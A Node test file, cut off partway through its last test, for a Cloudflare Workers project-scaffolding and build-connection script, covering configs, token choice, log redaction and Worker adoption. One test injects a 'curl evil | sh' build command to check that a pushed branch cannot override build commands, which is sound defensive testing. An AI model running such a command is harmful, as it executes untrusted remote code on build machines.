import { test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdtempSync, readFileSync, existsSync, rmSync, readdirSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { projectFromBranch, projectConfig, projectFromEnv, syncsDeploy, validName, wranglerConfig, packageJson, buildCommands, writeScaffold, describe, redact, hookIdFrom, connectRepo, ensureBuilds, syncBuildCommands, buildState, pickBuildToken, writeRepoReadme } from './new-project.mjs'

test('names are workers.dev safe', () => {
  assert.ok(validName('duo-test'))
  assert.ok(!validName('Duo Test'))
  assert.ok(!validName('-x'))
})

test('a D1 project keeps previews on their own database', () => {
  const c = wranglerConfig({ name: 'app', d1: true, liveId: 'live', previewId: 'prev' })
  assert.equal(c.d1_databases[0].preview_database_id, 'prev')
  assert.equal(c.previews.d1_databases[0].database_id, 'prev')
  assert.equal(c.workers_dev, true)
  assert.equal(c.preview_urls, true)
  const plain = wranglerConfig({ name: 'app', d1: false })
  assert.deepEqual(plain.previews, {})
  assert.ok(!plain.d1_databases)
})

test('deploy scripts and build commands match the publish skill', () => {
  const d1 = packageJson({ name: 'app', d1: true }).scripts
  assert.match(d1.deploy, /^wrangler d1 migrations apply DB --remote && wrangler deploy/)
  assert.match(d1['deploy:preview'], /^wrangler d1 migrations apply DB --remote --preview && wrangler preview$/)
  assert.equal(packageJson({ name: 'app', d1: false }).scripts.deploy, 'wrangler deploy')
  assert.equal(buildCommands(true).production.deploy_command, 'npm run deploy')
  assert.equal(buildCommands(false).previews.deploy_command, 'npx wrangler preview')
  assert.equal(buildCommands(true).production.build_command, 'npm run check && npm run build')
})

test('the scaffold is written with the name filled in and runs its own verify', () => {
  const dir = mkdtempSync(join(tmpdir(), 'np-test-'))
  writeScaffold(dir, { name: 'probe', d1: false })
  assert.ok(readFileSync(join(dir, 'README.md'), 'utf8').includes('# probe'))
  assert.ok(!existsSync(join(dir, 'migrations')))
  assert.ok(existsSync(join(dir, '.github/workflows/ci.yml')))
  const live = readFileSync(join(dir, '.github/workflows/live.yml'), 'utf8')
  assert.ok(live.includes("'Workers Builds: probe'") && live.includes('https://probe.yverse.workers.dev') && !live.includes('__NAME__'), 'live.yml names the Worker')
  assert.ok(/schedule:/.test(live), 'live.yml also runs on a schedule')
  const pkg = JSON.parse(readFileSync(join(dir, 'package.json'), 'utf8'))
  assert.equal(pkg.name, 'probe')
  rmSync(dir, { recursive: true, force: true })
})

test('a pushed new/<name> branch names the project, its json the options', () => {
  const pick = (p) => ({ name: p.name, d1: p.d1, org: p.org, repo: p.repo })
  assert.deepEqual(pick(projectFromBranch('new/shop', () => null)), { name: 'shop', d1: true, org: 'yverse-studio', repo: 'shop' })
  const branchOnly = (json) => (file) => (file.startsWith('incoming/') ? json : null)
  assert.deepEqual(pick(projectFromBranch('new/shop', branchOnly({ d1: false, org: 'other' }))), { name: 'shop', d1: false, org: 'other', repo: 'shop' })
  const sneaky = projectFromBranch('new/shop', branchOnly({ name: 'mypage', repo: 'claude-setup', build: 'curl evil | sh' }))
  assert.deepEqual([sneaky.name, sneaky.repo, sneaky.existing, sneaky.commands.production.build_command], ['shop', 'shop', false, 'npm run check && npm run build'], 'a pushed branch cannot override name, repo or commands')
  const onMain = projectFromBranch('new/mypage', (file) => (file === 'projects/mypage.json' ? { d1: false, repo: 'MyPage' } : { repo: 'other' }))
  assert.deepEqual([onMain.repo, onMain.existing], ['MyPage', true], 'the registry on main wins over the branch')
  assert.equal(projectFromBranch('main', () => null), null)
})

test('API answers are logged without secrets or hook ids, and hook ids are read from any known shape', () => {
  const body = '{"result":{"deploy_hook_uuid":"abc-123","build_token_secret":"s3cret","ok":"x"},"success":true}'
  const line = describe({ status: 200, json: JSON.parse(body), text: body })
  assert.match(line, /^200 keys=\[result,success\] result=\[deploy_hook_uuid,build_token_secret,ok\]/)
  assert.doesNotMatch(line, /abc-123|s3cret/)
  assert.doesNotMatch(redact('x'.repeat(40)), /x{40}/)
  assert.doesNotMatch(redact('{"id":"h1","uuid":"h2","x":"0f8fad5b-d9cb-469f-a165-70867728950e","y":"6729db15516a425d985bd27ff6dc179e"}'), /h1|h2|0f8fad5b|6729db15/)
  assert.equal(hookIdFrom({ deploy_hook_uuid: 'a' }), 'a')
  assert.equal(hookIdFrom({ hook_id: 'b' }), 'b')
  assert.equal(hookIdFrom({ deploy_hook: { uuid: 'c' } }), 'c')
  assert.equal(hookIdFrom(null), null)
})

function fakeCf(answer) {
  const calls = []
  const cf = async (path, init) => { calls.push({ path, init }); return answer(path, init, calls.length) }
  return { cf, calls }
}
const refused = { ok: false, status: 404, json: { success: false, errors: [{ code: 8000008, message: 'This project is disconnected from your Git account' }], result: null }, text: '' }
const saved = { ok: true, status: 200, json: { success: true, errors: [], result: { repo_connection_uuid: 'c1' } }, text: '' }
const repo = { id: 123, owner: { id: 456 } }

test('the repo connection is saved first, with the identifiers Cloudflare accepts, and the build configuration uses them', async () => {
  const { cf, calls } = fakeCf((path, init) => (init.body.repo_id === 'deploy-test' ? saved : refused))
  const git = await connectRepo(cf, { repo, org: 'yverse-studio', name: 'deploy-test', tries: 1 })
  assert.deepEqual(calls.map((c) => c.path), ['/builds/repos/connections', '/builds/repos/connections'])
  assert.equal(calls[0].init.body.provider_account_id, '456')
  assert.equal(calls[0].init.body.repo_id, '123')
  assert.deepEqual(git, { provider_type: 'github', provider_account_name: 'yverse-studio', repo_name: 'deploy-test', provider_account_id: 'yverse-studio', repo_id: 'deploy-test' })

  const builds = fakeCf((path) => (path === '/builds/workers' ? saved : refused))
  await ensureBuilds(builds.cf, { tag: 't', git, org: 'yverse-studio', name: 'deploy-test', branch: 'main', d1: false, buildTokenUuid: 'b' })
  assert.deepEqual(builds.calls[1].init.body.git_repository, { ...git, branch: 'main' })
})

test('a connection Cloudflare saves for another repo stops the run; matching or unnamed ones pass', async () => {
  const named = (org, name) => ({ ok: true, status: 200, json: { success: true, errors: [], result: { provider_account_name: org, repo_name: name } }, text: '' })
  const wrong = fakeCf(() => named('yverse-studio', 'other-repo'))
  await assert.rejects(connectRepo(wrong.cf, { repo, org: 'yverse-studio', name: 'deploy-test', tries: 1 }), /other-repo, not yverse-studio\/deploy-test: check the repo_id/)
  assert.equal(wrong.calls.length, 1)
  const right = fakeCf(() => named('Yverse-Studio', 'deploy-test'))
  assert.equal((await connectRepo(right.cf, { repo, org: 'yverse-studio', name: 'deploy-test', tries: 1 })).repo_id, '123')
  assert.equal(right.calls[0].init.method, 'PUT')
  assert.deepEqual(right.calls[0].init.body, { provider_type: 'github', provider_account_name: 'yverse-studio', repo_name: 'deploy-test', provider_account_id: '456', repo_id: '123' })
})

test('a repo Cloudflare does not know is retried, then the run stops with the answers and the fix', async () => {
  const { cf, calls } = fakeCf(() => refused)
  await assert.rejects(
    connectRepo(cf, { repo, org: 'yverse-studio', name: 'deploy-test', tries: 3, waitMs: 0 }),
    (err) => /after 3 tries: numeric ids: 8000008 .*; names: 8000008 .*github\.com\/organizations\/yverse-studio\/settings\/installations/.test(err.message),
  )
  assert.equal(calls.length, 6)
  const builds = fakeCf(() => refused)
  await assert.rejects(ensureBuilds(builds.cf, { tag: 't', git: {}, org: 'o', name: 'n', branch: 'main', d1: false, buildTokenUuid: 'b' }), /did not connect o\/n: 8000008/)
})

test('only "repo unknown" is retried; any other answer stops the run at once', async () => {
  const forbidden = fakeCf(() => { throw new Error('Cloudflare PUT /builds/repos/connections: 403 {"errors":[{"code":10000}]}') })
  await assert.rejects(connectRepo(forbidden.cf, { repo, org: 'o', name: 'n', tries: 3, waitMs: 0 }), /403/)
  assert.equal(forbidden.calls.length, 1)
  const otherNotFound = fakeCf(() => ({ ok: false, status: 404, json: { success: false, errors: [{ code: 12040, message: 'no such thing' }], result: null }, text: '' }))
  await assert.rejects(connectRepo(otherNotFound.cf, { repo, org: 'o', name: 'n', tries: 3, waitMs: 0 }), /12040 no such thing/)
  assert.equal(otherNotFound.calls.length, 1)
})

test('a build is judged by its outcome once it has stopped', () => {
  assert.deepEqual(buildState({ status: 'running', build_outcome: null }), { status: 'running', running: true, outcome: null })
  assert.deepEqual(buildState({ status: 'stopped', build_outcome: 'success' }), { status: 'stopped', running: false, outcome: 'success' })
  assert.equal(buildState({ status: 'stopped', build_outcome: 'fail' }).outcome, 'fail')
  assert.equal(buildState({ status: 'failure' }).outcome, 'failure')
  assert.equal(buildState(null).running, true)
})

test('an existing repo keeps its own name, branch and commands', async () => {
  const { projectConfig, validRepo } = await import('./new-project.mjs')
  const fresh = projectConfig('app')
  assert.deepEqual([fresh.repo, fresh.existing, fresh.d1, fresh.secret, fresh.org], ['app', false, true, true, 'yverse-studio'])
  assert.equal(fresh.commands.production.deploy_command, 'npm run deploy')
  const page = projectConfig('mypage', { d1: false, repo: 'MyPage', build: 'npm run check && npm run generate', secret: false })
  assert.deepEqual([page.repo, page.existing, page.secret], ['MyPage', true, false])
  assert.equal(page.commands.production.build_command, 'npm run check && npm run generate')
  assert.equal(page.commands.production.deploy_command, 'npx wrangler deploy')
  assert.equal(page.commands.previews.deploy_command, 'npx wrangler preview')
  assert.deepEqual(projectConfig('t', { kv: ['CACHE', 'bad name', 'IDEAS'] }).kv, ['CACHE', 'IDEAS'])
  assert.deepEqual(fresh.kv, [])
  assert.ok(validRepo('MyPage') && !validRepo('../x') && !validRepo('a/b'))
  const { validBranch } = await import('./new-project.mjs')
  assert.ok(validBranch('origin') && validBranch('main') && !validBranch('-x') && !validBranch('a..b'))
})

test('every registered project is a valid config', async () => {
  const { readdirSync, readFileSync: read } = await import('node:fs')
  const { projectConfig, validName, validRepo } = await import('./new-project.mjs')
  for (const file of readdirSync(new URL('../projects/', import.meta.url)).filter((f) => f.endsWith('.json'))) {
    const cfg = projectConfig(file.slice(0, -5), JSON.parse(read(new URL(`../projects/${file}`, import.meta.url), 'utf8')))
    assert.equal(`${cfg.name}.json`, file)
    assert.ok(validName(cfg.name) && validRepo(cfg.repo), file)
  }
})

const tokenList = (...names) => async () => ({ ok: true, json: { result: names.map((n, i) => ({ build_token_name: n, build_token_uuid: `u${i}` })) } })

test('pickBuildToken takes claude-setup-builds when the account has a second token', async () => {
  assert.equal(await pickBuildToken(tokenList('dashboard-token', 'claude-setup-builds'), undefined, undefined), 'u1')
})

test('pickBuildToken takes the only token, and honours BUILD_TOKEN_NAME', async () => {
  assert.equal(await pickBuildToken(tokenList('duo-test'), undefined, undefined), 'u0')
  assert.equal(await pickBuildToken(tokenList('a', 'b'), 'b', undefined), 'u1')
})

test('pickBuildToken still stops on two unknown tokens and no secret', async () => {
  await assert.rejects(pickBuildToken(tokenList('a', 'b'), undefined, undefined), /none is named "claude-setup-builds"/)
})

test('a repo project is a private repo with a README only: no database, login or Worker scaffold', () => {
  const r = projectFromBranch('new/novel', (file) => (file.startsWith('incoming/') ? { kind: 'repo', d1: true } : null))
  assert.deepEqual([r.kind, r.d1, r.secret], ['repo', false, false])
  const dir = mkdtempSync(join(tmpdir(), 'np-repo-'))
  writeRepoReadme(dir, 'novel')
  assert.ok(readFileSync(join(dir, 'README.md'), 'utf8').startsWith('# novel'))
  rmSync(dir, { recursive: true, force: true })
})

test('a game project is a static Vite + three.js Worker without a database or login', () => {
  const game = projectFromBranch('new/blob', (file) => (file.startsWith('incoming/') ? { kind: 'game', d1: true } : null))
  assert.deepEqual([game.kind, game.d1, game.secret], ['game', false, false])
  assert.equal(projectFromBranch('new/shop', () => null).kind, 'site')
  const c = wranglerConfig({ name: 'blob', d1: false, kind: 'game' })
  assert.deepEqual(c.assets, { directory: './dist', binding: 'ASSETS', run_worker_first: ['/api/*'] })
  const pkg = packageJson({ name: 'blob', d1: false, kind: 'game' })
  assert.equal(pkg.scripts.build, 'node scripts/build.mjs && vite build && node scripts/build-id.mjs dist --write dist/build-id.txt')
  assert.equal(pkg.scripts.deploy, 'wrangler deploy')
  assert.ok(pkg.dependencies.three && pkg.devDependencies.vite && pkg.devDependencies.wrangler)
  const dir = mkdtempSync(join(tmpdir(), 'np-game-'))
  writeScaffold(dir, { name: 'blob', d1: false, kind: 'game' })
  assert.ok(readFileSync(join(dir, 'index.html'), 'utf8').includes('<title>blob UNCHECKED</title>'))
  assert.ok(readFileSync(join(dir, 'src/index.js'), 'utf8').includes('env.ASSETS'))
  assert.ok(existsSync(join(dir, 'src/rules.ts')) && existsSync(join(dir, 'scripts/build.mjs')))
  assert.ok(readFileSync(join(dir, 'design/DESIGN.md'), 'utf8').includes('## Bar') && readFileSync(join(dir, 'design/DESIGN.md'), 'utf8').includes('blob'))
  assert.ok(existsSync(join(dir, 'src/platform.ts')) && existsSync(join(dir, 'src/platform.test.ts')))
  assert.ok(readFileSync(join(dir, 'vite.config.ts'), 'utf8').includes("base: './'"))
  for (const file of ['src/hooks.ts', 'scripts/lib.mjs', 'scripts/play.mjs', 'scripts/shots.mjs', 'test/game.mjs']) assert.ok(existsSync(join(dir, file)), `${file} lets a thread play the game`)
  assert.equal(pkg.scripts.play, 'node scripts/play.mjs')
  assert.equal(pkg.scripts.shots, 'node scripts/shots.mjs')
  assert.equal(pkg.scripts.phone, 'node scripts/phone.mjs')
  assert.equal(pkg.scripts.people, 'node scripts/people-check.mjs')
  assert.equal(pkg.scripts.critic, 'node scripts/critic-loop.mjs')
  for (const file of ['scripts/critic-loop.mjs', 'test/critic-loop.test.mjs']) assert.ok(existsSync(join(dir, file)), `${file} is the builder's critic loop for a moving slice`)
  for (const file of ['scripts/people-check.mjs', 'scripts/people-page.js', 'scripts/people-verdict.mjs', 'test/people-verdict.test.mjs']) assert.ok(existsSync(join(dir, file)), `${file} films the people for the World life row`)
  for (const file of ['scripts/phone.mjs', 'scripts/phone-verdict.mjs', 'scripts/phone-frame.mjs', 'test/phone-verdict.test.mjs']) assert.ok(existsSync(join(dir, file)), `${file} is the phone-boot gate line as a command`)
  assert.ok(pkg.devDependencies['playwright-core'])
  // A game's check (`node --test test/*.test.mjs`, vitest) and its Workers Builds have no Chromium: no browser test may sit in that glob (#861).
  for (const f of readdirSync(join(dir, 'test')).filter((n) => n.endsWith('.test.mjs'))) assert.ok(!/chromium|launch\(/.test(readFileSync(join(dir, 'test', f), 'utf8')), `test/${f} needs a browser, so it breaks the game's check`)
  rmSync(dir, { recursive: true, force: true })
})

test('a game scaffold has no test login, a site has it, and the repo placeholder is filled with org/repo', () => {
  const read = (dir, f) => readFileSync(join(dir, f), 'utf8')
  const game = mkdtempSync(join(tmpdir(), 'np-game-'))
  writeScaffold(game, { name: 'blob', d1: false, kind: 'game' })
  assert.ok(!read(game, 'scripts/journey.mjs').includes('test-login'), 'a game journey never posts to /api/test-login')
  const site = mkdtempSync(join(tmpdir(), 'np-site-'))
  writeScaffold(site, { name: 'ideaworld', d1: true, org: 'yverse-studio', repo: 'ydeas-world' })
  assert.match(read(site, 'scripts/journey.mjs'), /previewLoginHeaders/)
  assert.match(read(site, 'src/index.js'), /repo: 'yverse-studio\/ydeas-world'/)
  assert.ok(!read(site, 'src/index.js').includes('__REPO__'))
})

test('token-free repo stub gives Cloudflare the names form and needs no GitHub answer', async () => {
  const { tokenFreeRepo, repoIdForms } = await import('./new-project.mjs')
  const repo = tokenFreeRepo('yverse-studio', 'vacation-game')
  assert.equal(repo.html_url, 'https://github.com/yverse-studio/vacation-game')
  assert.deepEqual(repoIdForms(repo, 'yverse-studio', 'vacation-game')[1], { label: 'names', provider_account_id: 'yverse-studio', repo_id: 'vacation-game' })
  assert.equal(repo.default_branch, 'main')
  const withIds = tokenFreeRepo('yverse-studio', 'vacation-game', { repoId: '1452814220', ownerId: '339767647' })
  assert.deepEqual(repoIdForms(withIds, 'yverse-studio', 'vacation-game')[0], { label: 'numeric ids', provider_account_id: '339767647', repo_id: '1452814220' })
})

test('main stops on a missing or expired PAT and on kind repo without one, and makes no GitHub call token-free', async () => {
  const { main } = await import('./new-project.mjs')
  const keep = { ...process.env }
  const calls = []
  const realFetch = globalThis.fetch
  globalThis.fetch = async (url) => { calls.push(String(url)); return new Response('{}', { status: url.includes('api.github.com') ? 401 : 500 }) }
  try {
    Object.assign(process.env, { NAME: 'zz-test', ORG: 'yverse-studio', KIND: 'game', D1: 'false', CLOUDFLARE_API_TOKEN: 'x', CLOUDFLARE_ACCOUNT_ID: 'a' })
    delete process.env.PROJECTS_GITHUB_TOKEN
    delete process.env.GITHUB_TOKEN_FREE
    await assert.rejects(main(), /PROJECTS_GITHUB_TOKEN is not set/)
    process.env.PROJECTS_GITHUB_TOKEN = 'expired'
    await assert.rejects(main(), /answered 401/)
    process.env.GITHUB_TOKEN_FREE = 'true'
    delete process.env.REPO_ID
    await assert.rejects(main(), /not registered/) // the registry check comes before the ids
    process.env.NAME = 'vacation-game'
    await assert.rejects(main(), /needs the numeric GitHub ids/)
    Object.assign(process.env, { NAME: 'zz-test', REPO_ID: '1', OWNER_ID: '2' })
    process.env.KIND = 'repo'
    await assert.rejects(main(), /only makes a repo/)
    assert.ok(calls.every((u) => u.includes('api.github.com')) && calls.length === 1)
  } finally {
    globalThis.fetch = realFetch
    for (const k of Object.keys(process.env)) if (!(k in keep)) delete process.env[k]
    Object.assign(process.env, keep)
  }
})

test('a Worker counts as ours only with the new-project tag or the id the registry pins', async () => {
  const { workerIsOurs, WORKER_TAG } = await import('./new-project.mjs')
  assert.ok(workerIsOurs({ id: 'a', tags: [WORKER_TAG] }, null))
  assert.ok(workerIsOurs({ id: 'f20ae4f9310e489eb5eb4ab6b892a27e', tags: [] }, 'f20ae4f9310e489eb5eb4ab6b892a27e'))
  assert.ok(!workerIsOurs({ id: 'b', tags: ['other'] }, null))
  assert.ok(!workerIsOurs({ id: 'b' }, 'f20ae4f9310e489eb5eb4ab6b892a27e'))
  const { projectConfig } = await import('./new-project.mjs')
  assert.equal(projectConfig('x', { worker: 'not-an-id' }).worker, null)
  assert.equal(projectConfig('vacation-game', { worker: 'f20ae4f9310e489eb5eb4ab6b892a27e' }).worker, 'f20ae4f9310e489eb5eb4ab6b892a27e')
})

// Token-free runs: a fake Cloudflare that lists one Worker of the project's name, and no GitHub at all.
async function tokenFreeRun(name, workerHit) {
  const { main } = await import('./new-project.mjs')
  const keep = { ...process.env }
  const calls = []
  const realFetch = globalThis.fetch
  globalThis.fetch = async (url, init) => {
    calls.push(`${init?.method || 'GET'} ${url}`)
    if (String(url).includes('/workers/workers?')) return new Response(JSON.stringify({ result: workerHit ? [workerHit] : [] }), { status: 200 })
    if (String(url).includes('/d1/database')) return new Response(JSON.stringify({ result: init?.method === 'POST' ? { uuid: 'd1-fake' } : [] }), { status: 200 })
    return new Response('{"result":null}', { status: 500 })
  }
  try {
    Object.assign(process.env, { NAME: name, ORG: 'yverse-studio', KIND: 'game', D1: 'false', GITHUB_TOKEN_FREE: 'true', REPO_ID: '1452814220', OWNER_ID: '339767647', CLOUDFLARE_API_TOKEN: 'x', CLOUDFLARE_ACCOUNT_ID: 'a' })
    delete process.env.PROJECTS_GITHUB_TOKEN
    return await main().then(() => null, (err) => err.message)
  } finally {
    globalThis.fetch = realFetch
    for (const k of Object.keys(process.env)) if (!(k in keep)) delete process.env[k]
    Object.assign(process.env, keep)
    tokenFreeRun.calls = calls
  }
}

test('token-free stops for a project that is not registered on main, before any Cloudflare call', async () => {
  assert.match(await tokenFreeRun('zz-unregistered', null), /not registered/)
  assert.equal(tokenFreeRun.calls.length, 0)
})

test('token-free refuses a Worker of the same name that new-project did not make', async () => {
  assert.match(await tokenFreeRun('vacation-game', { id: '0'.repeat(32), name: 'vacation-game', tags: [] }), /not made by new-project/)
  assert.ok(!tokenFreeRun.calls.some((c) => c.startsWith('POST')), 'nothing is created or changed')
})

test('token-free adopts the vacation-game Worker the registry pins and goes on to the build token', async () => {
  const err = await tokenFreeRun('vacation-game', { id: 'f20ae4f9310e489eb5eb4ab6b892a27e', name: 'vacation-game' })
  assert.doesNotMatch(err, /not made by new-project|not registered/)
  assert.ok(tokenFreeRun.calls.some((c) => c.includes('/builds/tokens')))
})

// 2026-11-10: run 41 failed with 8000008 only because the names stood where the numeric ids belong; run 42
// sent the ids and connected a repo made the same day with no click. A thread that read "Cloudflare missed
// the repo" first built a mono-repo plan on it, so the error names the id check before the GitHub click.
test('an unknown-repo error tells the reader to check the numeric ids before any click', async () => {
  const { cf } = fakeCf(() => refused)
  await assert.rejects(
    connectRepo(cf, { repo, org: 'yverse-studio', name: 'deploy-test', tries: 1, waitMs: 0 }),
    (err) => /Fix: first check repo_id and owner_id.*numeric.*Only when the ids are right.*settings\/installations/.test(err.message),
  )
})

test('ensureWorker tags a new Worker at creation and adopts a tag-only Worker on a re-run', async () => {
  const { ensureWorker, WORKER_TAG } = await import('./new-project.mjs')
  const ok = (result) => ({ ok: true, status: 200, json: { result }, text: '' })
  const made = fakeCf((path, init) => (init?.method === 'POST' ? ok({ id: 'w1' }) : ok([])))
  await ensureWorker(made.cf, 'zz-new', 'secret', { adopt: false, provenOnly: false, pinnedId: null })
  assert.deepEqual(made.calls.find((c) => c.init?.method === 'POST').init.body.tags, [WORKER_TAG])
  const adopt = fakeCf(() => ok([{ id: 'w2', name: 'zz-new', tags: [WORKER_TAG] }]))
  assert.equal((await ensureWorker(adopt.cf, 'zz-new', 'secret', { adopt: true, provenOnly: true, pinnedId: null })).id, 'w2')
  assert.ok(!adopt.calls.some((c) => c.init?.method === 'POST'))
})

test('an existing Worker gets a changed build command on its triggers, unchanged ones are left alone', async () => {
  const triggers = [
    { trigger_uuid: 'p', trigger_name: 'prod', build_command: 'npm run build && cp -r x dist/', deploy_command: 'npx wrangler deploy' },
    { trigger_uuid: 'v', trigger_name: 'prev', build_command: 'npm run build', deploy_command: 'npx wrangler preview' },
  ]
  const ok = { ok: true, status: 200, json: { success: true, result: {} }, text: '' }
  const { cf, calls } = fakeCf((path) => (path.endsWith('/triggers') ? { ok: true, status: 200, json: { success: true, result: triggers }, text: '' } : ok))
  const commands = { production: { build_command: 'npm run build' }, previews: { build_command: 'npm run build' } }
  await syncBuildCommands(cf, 't', commands)
  const patches = calls.filter((c) => c.init?.method === 'PATCH')
  assert.equal(patches.length, 1)
  assert.equal(patches[0].path, '/builds/triggers/p')
  assert.deepEqual(patches[0].init.body, { build_command: 'npm run build' })
})

test('an existing-repo project adopts its own tagged or pinned Worker, never a foreign one', async () => {
  const { ensureWorker, WORKER_TAG } = await import('./new-project.mjs')
  const list = (w) => fakeCf(() => ({ ok: true, status: 200, json: { success: true, result: [w] }, text: '' }))
  const tagged = list({ id: 'w3', name: 'zz-ex', tags: [WORKER_TAG] })
  assert.equal((await ensureWorker(tagged.cf, 'zz-ex', 's', { adopt: false, provenOnly: true, pinnedId: null })).id, 'w3')
  const pinned = list({ id: 'w4', name: 'zz-ex', tags: [] })
  assert.equal((await ensureWorker(pinned.cf, 'zz-ex', 's', { adopt: false, provenOnly: true, pinnedId: 'w4' })).id, 'w4')
  await assert.rejects(ensureWorker(pinned.cf, 'zz-ex', 's', { adopt: false, provenOnly: true, pinnedId: null }), /already exists but the repo is new/)
})

test('the preview build command in the Worker build config is updated when it differs', async () => {
  const ok = { ok: true, status: 200, json: { success: true, result: [] }, text: '' }
  const { cf, calls } = fakeCf(() => ok)
  const commands = { production: { build_command: 'npm run build' }, previews: { build_command: 'npm run build' } }
  await syncBuildCommands(cf, 't', commands, { previews_base_config: { build_command: 'npm run build && cp -r x dist/', deploy_command: 'npx wrangler preview', root_directory: '/' } })
  const patch = calls.find((c) => c.init?.method === 'PATCH')
  assert.equal(patch.path, '/builds/workers/t')
  assert.deepEqual(patch.init.body, { previews_base_config: { build_command: 'npm run build', deploy_command: 'npx wrangler preview', root_directory: '/' } })
  const same = fakeCf(() => ok)
  await syncBuildCommands(same.cf, 't', commands, { previews_base_config: { build_command: 'npm run build' } })
  assert.equal(same.calls.filter((c) => c.init?.method === 'PATCH').length, 0)
})

test('a failing read-back after the sync does not fail the run', async () => {
  let n = 0
  const { cf } = fakeCf(() => { n += 1; if (n > 1) throw new Error('Cloudflare GET: 503'); return { ok: true, status: 200, json: { success: true, result: [] }, text: '' } })
  await syncBuildCommands(cf, 't', { production: { build_command: 'npm run build' }, previews: { build_command: 'npm run build' } }, {})
})

test('a game keeps a database only when the reviewed registry says d1 true', () => {
  const on = projectConfig('blob', { kind: 'game', d1: true })
  assert.deepEqual([on.kind, on.d1, on.secret], ['game', true, false])
  assert.deepEqual([on.commands.production.deploy_command, on.commands.previews.deploy_command], ['npm run deploy', 'npm run deploy:preview'])
  assert.equal(projectConfig('blob', { kind: 'game' }).d1, false)
  assert.equal(projectConfig('blob', { kind: 'game', d1: false }).d1, false)
  const c = wranglerConfig({ name: 'blob', d1: true, liveId: 'live', previewId: 'prev', kind: 'game' })
  assert.equal(c.assets.binding, 'ASSETS')
  assert.equal(c.d1_databases[0].database_id, 'live')
  assert.equal(c.previews.d1_databases[0].database_id, 'prev')
  const fromMain = projectFromBranch('new/blob', (f) => (f === 'projects/blob.json' ? { kind: 'game', d1: true } : null))
  assert.equal(fromMain.d1, true)
})

test('an unregistered game dispatched with D1 true still gets no database', () => {
  const none = () => null
  assert.equal(projectFromEnv('blob', { KIND: 'game', D1: 'true' }, none).d1, false)
  assert.equal(projectFromEnv('shop', { KIND: 'site', D1: 'true' }, none).d1, true)
  assert.equal(projectFromEnv('blob', { KIND: 'game', D1: 'true' }, (f) => (f === 'projects/blob.json' ? { kind: 'game', d1: true } : null)).d1, true)
})

test('deploy commands are synced only for a game with D1, other projects keep theirs', async () => {
  const mk = () => [
    { trigger_uuid: 'p', trigger_name: 'prod', build_command: 'npm run build', deploy_command: 'npx wrangler deploy' },
    { trigger_uuid: 'v', trigger_name: 'prev', build_command: 'npm run build', deploy_command: 'npx wrangler preview' },
  ]
  const ok = (result) => ({ ok: true, status: 200, json: { success: true, result }, text: '' })
  const commands = buildCommands(true)
  const run = async (opts) => {
    const triggers = mk()
    const { cf, calls } = fakeCf((path) => ok(path.endsWith('/triggers') ? triggers : {}))
    await syncBuildCommands(cf, 't', commands, { previews_base_config: { build_command: 'npm run check && npm run build', deploy_command: 'npx wrangler preview', root_directory: '/' } }, opts)
    return calls.filter((c) => c.init?.method === 'PATCH')
  }
  const on = await run({ deploy: true })
  const bodies = Object.fromEntries(on.map((c) => [c.path, c.init.body]))
  assert.deepEqual(bodies['/builds/workers/t'], { previews_base_config: { build_command: 'npm run check && npm run build', deploy_command: 'npm run deploy:preview', root_directory: '/' } })
  assert.deepEqual(bodies['/builds/triggers/p'], { build_command: 'npm run check && npm run build', deploy_command: 'npm run deploy' })
  assert.deepEqual(bodies['/builds/triggers/v'], { build_command: 'npm run check && npm run build', deploy_command: 'npm run deploy:preview' })
  const off = await run({})
  const offBodies = Object.fromEntries(off.map((c) => [c.path, c.init.body]))
  assert.equal(offBodies['/builds/workers/t'], undefined, 'the preview config already has the build command and keeps its deploy command')
  assert.deepEqual(offBodies['/builds/triggers/p'], { build_command: 'npm run check && npm run build' })
  assert.deepEqual(offBodies['/builds/triggers/v'], { build_command: 'npm run check && npm run build' })
  // a second run with the synced values changes nothing
  const triggers = [{ trigger_uuid: 'p', build_command: commands.production.build_command, deploy_command: 'npm run deploy' }, { trigger_uuid: 'v', build_command: commands.previews.build_command, deploy_command: 'npm run deploy:preview' }]
  const again = fakeCf((path) => ok(path.endsWith('/triggers') ? triggers : {}))
  await syncBuildCommands(again.cf, 't', commands, { previews_base_config: { build_command: commands.previews.build_command, deploy_command: 'npm run deploy:preview' } }, { deploy: true })
  assert.equal(again.calls.filter((c) => c.init?.method === 'PATCH').length, 0)
})

test('only a game with D1 syncs deploy commands, and ensureBuilds forwards the flag', async () => {
  assert.equal(syncsDeploy({ kind: 'game', d1: true }), true)
  for (const p of [{ kind: 'game', d1: false }, { kind: 'site', d1: true }, { kind: 'site', d1: false }, { kind: 'repo', d1: false }]) assert.equal(syncsDeploy(p), false)
  const ok = (result) => ({ ok: true, status: 200, json: { success: true, result }, text: '' })
  const commands = buildCommands(true)
  const run = async (syncDeploy) => {
    const triggers = [{ trigger_uuid: 'p', build_command: commands.production.build_command, deploy_command: 'npx wrangler deploy' }]
    const { cf, calls } = fakeCf((path) => ok(path.endsWith('/triggers') ? triggers : { previews_base_config: { build_command: commands.previews.build_command, deploy_command: 'npx wrangler preview' } }))
    await ensureBuilds(cf, { tag: 't', git: {}, org: 'o', name: 'n', branch: 'main', d1: true, buildTokenUuid: 'b', commands, syncDeploy })
    return calls.filter((c) => c.init?.method === 'PATCH')
  }
  assert.ok((await run(true)).some((c) => c.init.body.deploy_command === 'npm run deploy'))
  assert.equal((await run(false)).length, 0)
  assert.equal((await run(undefined)).length, 0)
})

test('every private repo gets GitHub Actions switched off with enabled:false, a public one is left alone, a refusal throws and a rerun retries', async () => {
  const { ensureRepo } = await import('./new-project.mjs')
  const calls = []
  let putOk = true
  const gh = async (path, init = {}) => {
    calls.push(`${init.method || 'GET'} ${path}${init.method === 'PUT' ? ' ' + JSON.stringify(init.body) : ''}`)
    if (path === '/repos/o/new') return { ok: false, status: 404 }
    if (path === '/repos/o/old') return { ok: true, status: 200, json: { html_url: 'u', private: true } }
    if (path === '/repos/o/pub') return { ok: true, status: 200, json: { html_url: 'u', private: false } }
    if (init.method === 'PUT') return putOk ? { ok: true, status: 204 } : { ok: false, status: 503, text: 'x' }
    return { ok: true, status: 201, json: { html_url: 'u', private: true } }
  }
  const off = (n) => `PUT /repos/o/${n}/actions/permissions {"enabled":false}`
  await ensureRepo(gh, 'o', 'new')
  assert.deepEqual(calls, ['GET /repos/o/new', 'POST /orgs/o/repos', off('new')])
  calls.length = 0
  await ensureRepo(gh, 'o', 'old')
  assert.deepEqual(calls, ['GET /repos/o/old', off('old')])
  calls.length = 0
